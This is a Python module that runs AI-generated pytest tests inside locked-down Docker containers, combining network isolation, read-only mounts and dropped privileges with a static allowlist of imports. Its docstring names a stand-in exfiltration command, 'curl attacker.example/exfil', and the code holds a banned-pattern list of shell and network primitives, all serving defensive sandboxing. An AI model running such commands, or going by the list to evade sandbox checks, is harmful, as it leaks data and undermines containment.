"""
Test Execution Agent -- Docker-isolated version.

Upgrade from the subprocess+allowlist version, kept for reference at
agents/executor_subprocess_fallback.py (used automatically if Docker isn't
available on this machine, per graph.py's node_execute). That version was
a real but incomplete defense -- anything running in the same OS process
space as the orchestrator, even in a subprocess, still shares the host
kernel, filesystem, and network. This version adds actual OS-level
isolation:

- The SUT and the test runner each run in their own container, on a
  dedicated Docker network created with --internal, meaning neither
  container has a route to the public internet. The runner can reach the
  SUT (by container hostname) and nothing else -- closing the "curl
  attacker.example/exfil" injection scenario at the network layer, not
  just via a static string check.
- The runner container: --read-only root filesystem (only /tmp is
  writable, via tmpfs), --cap-drop=ALL, --security-opt=no-new-privileges,
  a non-root user baked into the image, and hard memory/CPU/pids limits
  so a runaway or fork-bombing test can't affect the host or other runs.
- Generated test files are bind-mounted READ-ONLY into the container; the
  container cannot modify the files it's executing.
- The static import/pattern allowlist from the previous version is KEPT,
  not replaced -- defense in depth. Docker isolation limits blast radius
  if something dangerous runs; the static check tries to stop it from
  running at all. Neither layer alone is sufficient, and I'd rather have
  two imperfect layers than one I'm fully confident in.

Known limitation, stated rather than hidden: this still trusts the Docker
daemon and host kernel (no gVisor/Firecracker-level microVM isolation).
That's the next layer up if this ran against something that actually
mattered -- noted in DESIGN.md "what's next."
"""
import re
import subprocess
from pathlib import Path

ALLOWED_IMPORTS = {"requests", "pytest", "json", "uuid", "datetime", "re", "string", "typing"}
RERUN_COUNT = 5
NETWORK_NAME = "qe-agents-net"
SUT_CONTAINER = "qe-agents-sut"
RUNNER_IMAGE = "qe-agents-runner"
SUT_IMAGE = "qe-agents-sut"
DOCKER_DIR = Path(__file__).parent.parent / "docker"


def static_safety_check(code: str) -> list[str]:
    """Mechanical guard, independent of the LLM's own good behavior and
    independent of the container boundary -- belt and suspenders."""
    violations = []
    for m in re.finditer(r"^\s*(?:import|from)\s+([\w\.]+)", code, re.MULTILINE):
        root = m.group(1).split(".")[0]
        if root not in ALLOWED_IMPORTS:
            violations.append(f"disallowed import: {root}")
    for banned in ["subprocess", "os.system", "socket", "eval(", "exec(", "curl", "__import__"]:
        if banned in code:
            violations.append(f"banned pattern: {banned}")
    return violations


def _run(cmd, **kwargs):
    return subprocess.run(cmd, capture_output=True, text=True, **kwargs)


def docker_available() -> bool:
    try:
        return _run(["docker", "info"]).returncode == 0
    except FileNotFoundError:
        return False


def ensure_network():
    """Isolated internal network: containers on it can talk to each other,
    but --internal means Docker gives them no route out to the internet."""
    existing = _run(["docker", "network", "ls", "--filter", f"name=^{NETWORK_NAME}$", "-q"])
    if not existing.stdout.strip():
        r = _run(["docker", "network", "create", "--internal", NETWORK_NAME])
        if r.returncode != 0:
            raise RuntimeError(f"failed to create docker network: {r.stderr}")


def build_images():
    for name, dockerfile in [(SUT_IMAGE, "Dockerfile.sut"), (RUNNER_IMAGE, "Dockerfile.runner")]:
        r = _run(["docker", "build", "-t", name, "-f", str(DOCKER_DIR / dockerfile), str(DOCKER_DIR.parent)])
        if r.returncode != 0:
            raise RuntimeError(f"failed to build {name}: {r.stderr}")


def start_sut():
    """Publishes 8000:8000 so the HOST (this script, fetching the OpenAPI
    spec for Planning) can reach the SUT before the pipeline otherwise
    needs the internal Docker network. This does NOT weaken isolation: a
    published port is inbound-only (host -> container); the network's
    --internal flag independently blocks the container's OUTBOUND route
    to the public internet regardless of published ports."""
    _run(["docker", "rm", "-f", SUT_CONTAINER])  # clean slate if a prior run crashed
    r = _run(["docker", "run", "-d", "--name", SUT_CONTAINER,
              "--network", NETWORK_NAME, "-p", "8000:8000", SUT_IMAGE])
    if r.returncode != 0:
        raise RuntimeError(f"failed to start SUT container: {r.stderr}")


def stop_sut():
    _run(["docker", "rm", "-f", SUT_CONTAINER])


def run(generated_tests: list, sandbox_dir: str, base_url: str = None) -> dict:
    """base_url is accepted for interface parity with the fallback executor
    but ignored here -- the runner reaches the SUT by its container
    hostname on the internal network instead."""
    sandbox = Path(sandbox_dir)
    sandbox.mkdir(parents=True, exist_ok=True)
    (sandbox / "conftest.py").write_text(
        'import pytest\n@pytest.fixture\ndef base_url():\n    return "http://qe-agents-sut:8000"\n'
    )

    rejected = []
    accepted_files = []
    for t in generated_tests:
        violations = static_safety_check(t["code"])
        if violations:
            rejected.append({"scenario_id": t["scenario_id"], "violations": violations})
            continue
        fpath = sandbox / f"test_{t['scenario_id']}.py"
        fpath.write_text("import requests\n" + t["code"])
        accepted_files.append(fpath)

    ensure_network()
    build_images()

    results = []
    for fpath in accepted_files:
        outcomes = []
        proc = None
        for attempt in range(1, RERUN_COUNT + 1):
            proc = _run([
                "docker", "run", "--rm",
                "--network", NETWORK_NAME,
                "--read-only", "--tmpfs", "/tmp",
                "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges",
                "--memory", "256m", "--cpus", "0.5", "--pids-limit", "64",
                "-v", f"{fpath.resolve()}:/sandbox/{fpath.name}:ro",
                "-v", f"{(sandbox / 'conftest.py').resolve()}:/sandbox/conftest.py:ro",
                "-w", "/sandbox",
                RUNNER_IMAGE,
                "python", "-m", "pytest", fpath.name, "-q", "--tb=short",
            ], timeout=30)
            outcomes.append(proc.returncode == 0)
            if proc.returncode == 0:
                break
        pass_count = sum(outcomes)
        fail_count = len(outcomes) - pass_count
        results.append({
            "scenario_id": fpath.stem.replace("test_", ""),
            "test_name": fpath.name,
            "outcome": "pass" if pass_count == len(outcomes) else
                       ("fail" if pass_count == 0 else "flaky_signal"),
            "attempts": len(outcomes),
            "pass_count": pass_count,
            "fail_count": fail_count,
            "stderr_tail": (proc.stdout + proc.stderr)[-800:] if pass_count < len(outcomes) else "",
        })

    return {"results": results, "rejected_for_safety": rejected}
